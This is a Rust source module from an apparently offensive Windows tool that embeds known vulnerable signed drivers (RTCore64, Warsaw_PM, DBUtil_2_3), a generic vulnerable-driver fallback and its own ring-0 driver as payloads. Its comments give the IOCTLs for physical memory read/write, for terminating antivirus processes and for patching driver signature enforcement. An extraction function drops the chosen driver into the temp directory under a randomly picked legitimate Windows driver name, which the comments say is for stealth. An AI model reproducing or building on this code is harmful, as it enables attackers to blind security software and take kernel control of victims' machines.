//! # Embedded Driver Payloads
//!
//! Driver .sys bytes compiled directly into the ZTL binary at build time.
//! On any target system — no external files needed.
//!
//! ## How it works
//! - `build.rs` detects which .sys files exist in `src/privesc/driver/`
//! - Sets cfg flags: `has_rtcore64_payload`, `has_warsaw_payload`, etc.
//! - This module uses `include_bytes!()` to embed the bytes
//!
//! ## Adding a new driver
//! Place the .sys file in `src/privesc/driver/` and rebuild.
//! The build script auto-detects it and embeds it.

#![cfg(target_os = "windows")]

/// RTCore64.sys — MSI Afterburner driver (physical memory R/W)
/// IOCTL 0x80002048: read, 0x8000204C: write physical memory
#[cfg(has_rtcore64_payload)]
pub static RTCORE64_BYTES: &[u8] =
    include_bytes!("../../src/privesc/driver/rtcore64.sys");

#[cfg(not(has_rtcore64_payload))]
pub static RTCORE64_BYTES: &[u8] = &[];

/// Warsaw_PM (GbpSv.sys) — Diebold Nixdorf banking driver (kill AV)
/// IOCTL 0x22201C: terminate process by PID
#[cfg(has_warsaw_payload)]
pub static WARSAW_BYTES: &[u8] =
    include_bytes!("../../src/privesc/driver/warsaw_pm.sys");

#[cfg(not(has_warsaw_payload))]
pub static WARSAW_BYTES: &[u8] = &[];

/// DBUtil_2_3.sys — Dell BIOS driver (physical memory R/W)
/// Alternate to RTCore64 for DSE patching
#[cfg(has_dbutil_payload)]
pub static DBUTIL_BYTES: &[u8] =
    include_bytes!("../../src/privesc/driver/dbutil_2_3.sys");

#[cfg(not(has_dbutil_payload))]
pub static DBUTIL_BYTES: &[u8] = &[];

/// ZtlDriver.sys — ZTL's own kernel driver (full ring-0)
#[cfg(has_ztldrv_payload)]
pub static ZTLDRV_BYTES: &[u8] =
    include_bytes!("../../src/privesc/driver/ztldrv.sys");

#[cfg(not(has_ztldrv_payload))]
pub static ZTLDRV_BYTES: &[u8] = &[];

/// Generic vulnerable driver fallback
#[cfg(has_vulndriver_payload)]
pub static VULNDRIVER_BYTES: &[u8] =
    include_bytes!("../../src/privesc/driver/vulndriver.sys");

#[cfg(not(has_vulndriver_payload))]
pub static VULNDRIVER_BYTES: &[u8] = &[];

/// Returns the bytes for a driver payload by service name.
/// Returns empty slice if not embedded at build time.
pub fn get_payload(service_name: &str) -> &'static [u8] {
    match service_name.to_lowercase().as_str() {
        "rtcore64"    => RTCORE64_BYTES,
        "warsaw_pm"   => WARSAW_BYTES,
        "dbutil_2_3"  => DBUTIL_BYTES,
        "ztldrv"      => ZTLDRV_BYTES,
        _             => VULNDRIVER_BYTES,
    }
}

/// Check if a driver payload is embedded (non-empty).
pub fn has_payload(service_name: &str) -> bool {
    !get_payload(service_name).is_empty()
}

/// Extract an embedded payload to a temp file. Returns the path.
pub fn extract_to_temp(service_name: &str) -> Result<std::path::PathBuf, String> {
    let payload = get_payload(service_name);
    if payload.is_empty() {
        return Err(format!("No embedded payload for '{}'", service_name));
    }

    // Write to temp dir with random name for stealth
    let temp_dir = std::env::temp_dir();
    // Use a name that looks like a legit Windows driver
    let fake_names = [
        "WudfPf.sys", "HDAudBus.sys", "dxgkrnl.sys",
        "nvlddmkm.sys", "iaStorAVC.sys", "MsSecFlt.sys",
    ];
    let idx = (std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .subsec_nanos() as usize) % fake_names.len();
    let filename = fake_names[idx];
    let path = temp_dir.join(filename);

    std::fs::write(&path, payload)
        .map_err(|e| format!("Extract {} to {}: {}", service_name, path.display(), e))?;

    Ok(path)
}
